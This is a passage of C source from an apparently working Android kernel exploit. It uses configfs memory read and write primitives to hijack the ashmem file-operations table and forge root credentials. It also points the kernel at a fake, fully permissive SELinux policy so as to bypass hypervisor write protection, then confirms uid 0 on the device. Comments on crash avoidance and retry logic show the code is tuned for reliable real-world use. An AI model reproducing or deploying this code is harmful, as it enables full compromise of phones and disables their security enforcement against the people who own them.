              pr_warning("rootsvc: r1 not done within 1.5s, restoring jar now\n");
            uint64_t h2[2] = {0, 0};
            uint64_t sec2 = 0;
            configfs_read_once(fd, fobj2, h2, sizeof(h2));
            configfs_read_once(fd, fobj2 + CRED_SECURITY_OFF, &sec2, sizeof(sec2));
            gid0_dbg("P R1_DONE usage=%u uid=%u gid=%u sec=%016llx\n",
                     (unsigned)(uint32_t)h2[0], (unsigned)(uint32_t)(h2[0] >> 32),
                     (unsigned)(uint32_t)h2[1], (unsigned long long)sec2);
            gid0_finish_fake_jar(fd, real_jar, (uintptr_t)orig_sec, fobj2);
            /* Same pin for the non-init mode: the r1 commit puts the old
             * (page-backed) fobj cred, which must not reach kmem_cache_free. */
            configfs_write_once(fd, fobj2, &immortal, sizeof(immortal));
            gid0_dbg("P PIN2 usage=%08x\n", immortal);
            pshm->gid_sec_restored = 1;
            pshm->gid_r2 = 1;
            if (!wait_u32(&pshm->gid_r2_done, 1, 4000))
              pr_warning("rootsvc: r2 ack missing\n");
          }
          pr_info("rootsvc: final security=%s (blob kept=%d, tsec=%016llx)\n",
                  keep_final_sid ? (pshm->gid0_rs ? "real-blob"
                                                  : (scratch ? "bss-tsec" : "page-tsec"))
                                 : "orig",
                  keep_final_sid ? 1 : 0, (unsigned long long)tsec);
        } else {
          /* no fake-jar arm: nothing will restore a blob, let the worker go */
          pshm->gid_sec_restored = 1;
        }
        }
        if (!wait_u32(&pshm->relay_ready, 1, 8000))
          pr_warning("rootsvc: relay_ready still 0 after 8s\n");
        pr_success("rootsvc: ready legit=%d armed=%d setresgid=%d(%d) "
                   "setgroups=%d(%d) recommit=%d r1=%d(%d) uid=%u gid=%u "
                   "relay=%d(%d) ready=%u pid0=%d/%d/%d\n",
                   legit_sg, armed, (int)pshm->gid0_sg, (int)pshm->gid0_sge,
                   (int)pshm->gid0_gr, (int)pshm->gid0_gre, (int)pshm->gid0_rs,
                   (int)pshm->gid_r1_done, (int)pshm->gid0_r1e,
                   (unsigned)pshm->gid0_uid, (unsigned)pshm->gid0_gid,
                   (int)pshm->relay_pid, (int)pshm->relay_errno,
                   (unsigned)pshm->relay_ready, (int)pshm->pid0_ready,
                   (int)pshm->pid0_zeroed, (int)pshm->pid0_restored);
        fsync(1);
        /* Did the worker survive, and with which HKIP bits?  A SIGKILL here is
         * HKIP's force_sig, an exit means the worker is still serving. */
        {
          int ws = 0;
          pid_t wr = waitpid(rr.pid, &ws, WNOHANG);
          if (wr == rr.pid)
            pr_warning("rootsvc: worker pid=%d already reaped signaled=%d sig=%d "
                       "code=%d\n",
                       (int)rr.pid, WIFSIGNALED(ws), WIFSIGNALED(ws) ? WTERMSIG(ws) : 0,
                       WIFEXITED(ws) ? WEXITSTATUS(ws) : -1);
          else
            pr_info("rootsvc: worker pid=%d alive (waitpid=%d errno=%d)\n", (int)rr.pid,
                    (int)wr, errno);
        }
        hkip_report(fd, "worker_after", (int)rr.pid);
        if (pshm->relay_pid > 0)
          hkip_report(fd, "relay_child", (int)pshm->relay_pid);

        /* REAL enforcement-layer permissions.  The selinux_pool (policydb,
         * permissive_map, avtab) is Stage-2 write-protected by the HKIP
         * hypervisor (verified: alias writes are silently dropped, direct
         * pool-VA writes Oops 9600004f) -- pool edits are impossible.
         * Strategy (hvc3): copy the policydb header into our own writable
         * page with a DENSE permissive ebitmap, redirect selinux_state.policy
         * (.data, writable) at the fake, and flush the AVC cache so every
         * future decision is recomputed through our permissive bits.
         * The threshold pin below stops LRU churn of the (now permissive)
         * cached decisions. */
        const char *perm_env = getenv("SVC_PERM");
        int perm_on = !perm_env || strcmp(perm_env, "0") != 0;
        uint64_t pol_ptr = 0;
        {
          uintptr_t st_a = canon_addr(KIMAGE_TEXT_BASE + SELINUX_STATE_OFF);
          configfs_read_once(fd, st_a + SELINUX_POLICY_OFF, &pol_ptr, 8);
        }
        if (perm_on) {
          /* SVC_HVC3 (default ON): fake-policydb redirect -- the working
           * real-permission path (init + toolbox/shell/su permissive). */
          const char *h3e = getenv("SVC_HVC3");
          if ((!h3e || strcmp(h3e, "0") != 0) && rs.init_type && pol_ptr &&
              (pol_ptr >> 48) == 0xffffULL) {
            hvc3_fake_policydb(fd, page_base, pol_ptr, rs.init_type);
          }
          /* detach the dangling pi_blocked_on so no future PI walk can
           * re-enter our consumed fake tree */
          /* PI cleanup needs a raw write to task_struct (a slab object):
           * the hvc/configfs path IS copy_to_user -> HARDENED_USERCOPY BUG
           * (pstore 382s usercopy_abort).  Only the EL1 ret-chain (SVC_HVC)
           * can do it; keep it opt-in until that path is re-enabled. */
          const char *pce = getenv("SVC_PI_CLEAN");
          if (pce && strcmp(pce, "1") == 0)
            hvc3_pi_cleanup(fd, page_base, g_exp64_pid);
          pr_success("rootsvc: hvc3 permissive live tsec=%016llx init=%u\n",
                     (unsigned long long)tsec, svc_sid);
          pshm->perm_ok = 1;
          fsync(1);
        }
      }
      root_child_done = 1;
      atomic_store(&cfi_stage_done, 1);
      SYSCHK(close(fd));
      return 1;
    }

    char go = patched ? 'G' : 'N';
    if (pg[1] >= 0) {
      ssize_t gw = write(pg[1], &go, 1);
      (void)gw;
      close(pg[1]);
    }
    pr_info("fk3: released go=%c\n", go);
    fsync(1);

    char rbuf[256];
    memset(rbuf, 0, sizeof(rbuf));
    int got = 0;
    for (int t = 0; t < 50; t++) {
      int rf = open("/dev/.hagisk_dev/ROOT_SUCCESS", O_RDONLY);
      if (rf >= 0) {
        ssize_t rn = read(rf, rbuf, sizeof(rbuf) - 1);
        close(rf);
        if (rn > 0) {
          got = 1;
          break;
        }
      }
      usleep(100000);
    }
    pr_success("fk3: ROOT_SUCCESS read=%d content=\"%s\"\n", got, rbuf);
    if (got && (strstr(rbuf, "UID=0") || strstr(rbuf, "uid=0"))) {
      root_child_done = 1;
      pr_success("fk3: REAL uid=0 verified on device\n");
    }
    atomic_store(&cfi_stage_done, 1);
    SYSCHK(close(fd));
    return 1;
  }

  pr_info("cfi step: pipe/root stage\n");
  int installed = 0;
  pipe_stage_attempts = 0;

  if (!installed) {
    pr_info("cfi step: root install via configfs primitives\n");
    installed = install_android_root(fd);
    if (!installed) {
      /* Structural blocker: retrying inside the same process only piles up
       * KernelSnitch sprays and parked children until the device panics. */
      pr_warning("cfi: root stage blocked, aborting route (no retry)\n");
      atomic_store(&exploit_abort, 1);
    }
  }

  if (!installed) {
    cfi_last_step = 8;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t after = 0;
  ssize_t ra = configfs_read_once(fd, misc_fops, &after, sizeof(after));
  fops_after = after;
  if (ra != (ssize_t)sizeof(after) || after != canon_addr(ASHMEM_FOPS)) {
    cfi_last_step = 6;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t null_owner = 0;
  ssize_t owner = configfs_write_once(fd, fake_fops, &null_owner, sizeof(null_owner));
  cfi_owner_ret = owner;
  SYSCHK(close(fd));
  if (owner == (ssize_t)sizeof(null_owner) && restore == (ssize_t)sizeof(original_fops)) {
    cfi_last_step = 0;
    cfi_last_errno = 0;
    atomic_store(&cfi_stage_done, 1);
    return 1;
  }
  cfi_last_step = 7;
  cfi_last_errno = errno;
  return 0;

fail:
  if (cfi_attempts >= CFI_MAX_ATTEMPTS) {
    pr_warning("cfi: hit CFI_MAX_ATTEMPTS=%d, stopping route\n", CFI_MAX_ATTEMPTS);
    atomic_store(&exploit_abort, 1);
  }
  pr_warning("cfi stage failed step=%d errno=%d dirty=%d can_read_back=%d "
             "write_ret=%zd restore_ret=%zd owner_ret=%zd attempts=%d\n",
             cfi_last_step, cfi_last_errno, dirty, can_read_back, cfi_write_ret,
             cfi_restore_ret, cfi_owner_ret, cfi_attempts);
  /* dirty only tracks THIS stage's write; the exp64 chain already installed
   * fake_fops into ashmem_misc.fops before CFI ever ran (g_exp64_pid set on
   * chain completion).  A step-4 ENOTTY with dirty=0 left the fake table
   * live -> vendor HAL opened /dev/ashmem -> try_module_get(garbage owner)
   * -> Oops panic (pstore 170s).  Restore whenever the chain landed. */
  int restore_ok = not_hijacked || !(dirty || g_exp64_pid > 0);
  if (!restore_ok) {
    uint64_t original_fops_fail = canon_addr(ASHMEM_FOPS);
    /* A single pwrite occasionally returns EINVAL after the failed chain
     * (stale forged buffer); retry a few times before declaring poison. */
    for (int i = 0; i < 3 && !restore_ok; i++) {
      errno = 0;
      cfi_restore_ret = configfs_write_once(fd, misc_fops, &original_fops_fail,
                                            sizeof(original_fops_fail));
      if (cfi_restore_ret == (ssize_t)sizeof(original_fops_fail)) {
        restore_ok = 1;
      } else {
        usleep(1000);
      }
    }
    pr_warning("cfi fail-path restore misc_fops=%016zx <- %016llx ret=%zd "
               "errno=%d ok=%d\n",
               misc_fops, (unsigned long long)original_fops_fail, cfi_restore_ret, errno,
               restore_ok);
    if (can_read_back && restore_ok) {
      uint64_t after_fail = 0;
      if (configfs_read_once(fd, misc_fops, &after_fail, sizeof(after_fail)) ==
          (ssize_t)sizeof(after_fail)) {
        fops_after = after_fail;
        if (after_fail != original_fops_fail) {
          restore_ok = 0;
        }
      }
    }
    /* Even on failure make the fake table itself harmless for any file that
     * was opened while it was installed: a NULL owner makes try_module_get()
     * a no-op (the old pstore 170s Oops). */
    uint64_t null_owner_fail = 0;
    cfi_owner_ret =
        configfs_write_once(fd, fake_fops, &null_owner_fail, sizeof(null_owner_fail));
  }
  if (!restore_ok) {
    /*
     * MRX: distinguish the two dead-channel shapes.
     *
     * - ENOTTY (the fresh fd's f_op->unlocked_ioctl is NULL): the exp64 punch
     *   landed but the payload page is a ZERO page (reclaim race).  A zero
     *   table has NULL open/release/ioctl, so any fd opened on it is inert --
     *   open and close are safe no-ops and there is no garbage owner for
     *   try_module_get to deref.  The NEXT attempt's erase overwrites
     *   misc_fops with its own fake_fops anyway, so retrying this boot is
     *   safe: do NOT poison, do NOT hard-stop, just fail this attempt.
     * - Anything else (garbage table / partial writes): keep the original
     *   hard stop -- a non-NULL wrong fops member is what panics filp_close.
     */
    if (cfi_last_errno == ENOTTY) {
      pr_warning("cfi restore failed with ENOTTY: fake table is a zero page "
                 "(reclaim miss); table ops are all NULL so retrying this "
                 "boot is safe -- leaving retry gate open\n");
    } else {
      pr_warning("cfi restore failed: misc_fops left patched; no retry this "
                 "boot\n");
      cfi_restore_failed = 1;
      /* Hard stop: the cfi_thread loops until exploit_abort or success.  With
       * misc_fops still patched, another iteration would open /dev/ashmem on a
       * NULL/garbage f_op and die in filp_close (CFI -> blackbox reboot). */
      atomic_store(&exploit_abort, 1);
    }
  }
  SYSCHK(close(fd));
  return 0;
}
